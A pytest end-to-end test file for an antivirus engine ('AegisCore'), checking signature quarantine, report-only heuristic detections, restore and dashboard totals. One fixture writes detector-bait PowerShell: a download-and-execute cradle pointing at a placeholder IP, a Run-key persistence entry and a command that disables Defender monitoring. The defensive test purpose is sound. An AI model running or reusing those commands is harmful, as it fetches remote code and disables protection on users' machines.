"""End-to-end: real AegisCore in a temp data dir, real scanner/pipeline/quarantine."""
from __future__ import annotations

import base64
import os

import pytest

from aegis.service import AegisCore, selftest_payloads


@pytest.fixture
def core(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("AEGIS_NO_TOAST", "1")
    c = AegisCore()
    yield c
    c.close()


def heuristic_ml_only_script() -> bytes:
    """Benign text that merely *looks* like a downloader to the heuristic and ML layers (no signature)."""
    return ("powershell -NoProfile -WindowStyle Hidden -EncodedCommand " + base64.b64encode(b"x" * 400).decode() + "\r\n"
            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\r\n"
            "Invoke-Expression ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)))\r\n"
            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d c:\\t.exe\r\n"
            "Set-MpPreference -DisableRealtimeMonitoring $true\r\n").encode()


@pytest.fixture
def tree(tmp_path):
    t = tmp_path / "tree"
    (t / "sub").mkdir(parents=True)
    (t / "sig_hash.bin").write_bytes(selftest_payloads()["hash"])
    (t / "sub" / "sig_pattern.dat").write_bytes(selftest_payloads()["pattern"])
    (t / "sub" / "notes.txt").write_text("Meeting notes. Nothing suspicious here.\n" * 30)
    (t / "data.csv").write_text("a,b,c\n1,2,3\n" * 100)
    (t / "heur_only.ps1").write_bytes(heuristic_ml_only_script())
    return t


def scan(core, tree):
    sid = core.scanner.start("custom", [str(tree)])
    assert core.scanner.wait(sid, 90)
    return sid


def test_custom_scan_quarantines_signature_hits_only(core, tree, tmp_path):
    sid = scan(core, tree)
    st = core.scanner.get_status(sid)
    assert st["status"] == "completed" and st["files_scanned"] == 5
    # signature hits: quarantined, originals gone
    assert not (tree / "sig_hash.bin").exists() and not (tree / "sub" / "sig_pattern.dat").exists()
    items = core.quarantine.list()
    assert {os.path.basename(i["orig_path"]) for i in items} == {"sig_hash.bin", "sig_pattern.dat"}
    # benign files untouched
    assert (tree / "sub" / "notes.txt").exists() and (tree / "data.csv").exists()
    # audit trail
    msgs = [e["message"] for e in core.db.query("SELECT message FROM events WHERE module='quarantine'")]
    assert msgs.count("file quarantined") == 2
    # restore to a different path keeps the bytes
    qi = next(i for i in items if i["orig_path"].endswith("sig_hash.bin"))
    out = core.quarantine.restore(qi["id"], str(tmp_path / "restored" / "r.bin"))
    assert open(out, "rb").read() == selftest_payloads()["hash"]
    assert "file restored" in [e["message"] for e in core.db.query("SELECT message FROM events WHERE module='quarantine'")]


def test_heuristic_ml_only_detection_is_never_auto_actioned(core, tree):
    sid = scan(core, tree)
    script = tree / "heur_only.ps1"
    assert script.exists(), "a heuristic/ML-only finding must never be deleted or moved automatically"
    assert all("heur_only" not in i["orig_path"] for i in core.quarantine.list())
    dets = {os.path.basename(d["path"]): d for d in core.list_detections(scan_id=sid)}
    assert "heur_only.ps1" in dets, "the fixture should be flagged by the heuristic+ML layers"
    d = dets["heur_only.ps1"]
    assert d["status"] == "open" and d["action"] == "reported"
    layers = d["layers"]
    assert not layers.get("signature", {}).get("hit")
    # it stays pending until the user decides
    assert core.status()["state"] in ("threat", "attention")
    assert any(c["code"] in ("threat", "open") for c in core.status()["causes"])
    # user explicitly quarantines, then it is reversible
    core.quarantine_detection(d["id"])
    assert not script.exists()
    qid = next(i["id"] for i in core.quarantine.list() if i["orig_path"].endswith("heur_only.ps1"))
    core.quarantine.restore(qid)
    assert script.exists()


def test_ignore_once_clears_pending(core, tree):
    sid = scan(core, tree)
    d = next(x for x in core.list_detections(scan_id=sid) if x["path"].endswith("heur_only.ps1"))
    core.ignore_detection(d["id"])
    assert core.list_detections(status="open") == []
    assert (tree / "heur_only.ps1").exists()


def test_scan_file_wrapper_and_web_download_check(core, tmp_path):
    p = tmp_path / "x.bin"
    p.write_bytes(selftest_payloads()["hash"])
    assert core.scan_file(str(p)).verdict.value == "malicious"
    res = core.web.check_download(str(p), "http://example.com/x.bin")
    assert res["file"]["verdict"] == "malicious"


def test_realtime_threat_event_flow(core, tmp_path):
    """A real-time module finding is persisted as an alert and stays pending until the user acts."""
    p = tmp_path / "dl" / "heur.ps1"
    p.parent.mkdir()
    p.write_bytes(heuristic_ml_only_script())
    f = core.realtime.scan_path(str(p), "created")
    assert f is not None and f.verdict.value in ("malicious", "suspicious")
    assert p.exists()  # reported only
    alerts = core.db.query("SELECT data FROM events WHERE module='alerts'")
    assert alerts and '"pending": true' in alerts[0]["data"]
    pending = core.list_detections(status="open")
    assert pending and pending[0]["source"] == "realtime"


def test_dashboard_aggregates(core, tree):
    scan(core, tree)
    d = core.dashboard()
    assert d["last_scan"]["files_scanned"] == 5
    assert d["quarantine_count"] == 2 and d["threats_blocked"] == 2
    assert d["open_detections"] >= 1
    assert d["status"]["state"] in ("threat", "attention")
    assert d["scan_history"] and d["health"]["db_ok"]


def test_module_failure_does_not_take_down_core(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "d2"))
    monkeypatch.setenv("AEGIS_NO_TOAST", "1")
    import aegis.protection.behavior as beh

    def boom(self, *a, **k):
        raise RuntimeError("module exploded")
    monkeypatch.setattr(beh.BehaviorMonitor, "__init__", boom)
    c = AegisCore()
    try:
        assert c.behavior is None and "behavior" in c.errors
        c.start()
        assert c.dashboard()["status"]["state"] in ("protected", "attention", "threat")
        assert c.toggle("behavior", True)["enabled"] is True
    finally:
        c.close()


def test_selftest_cli(capsys):
    from aegis.main import selftest
    assert selftest() == 0
    assert '"result": "PASS"' in capsys.readouterr().out
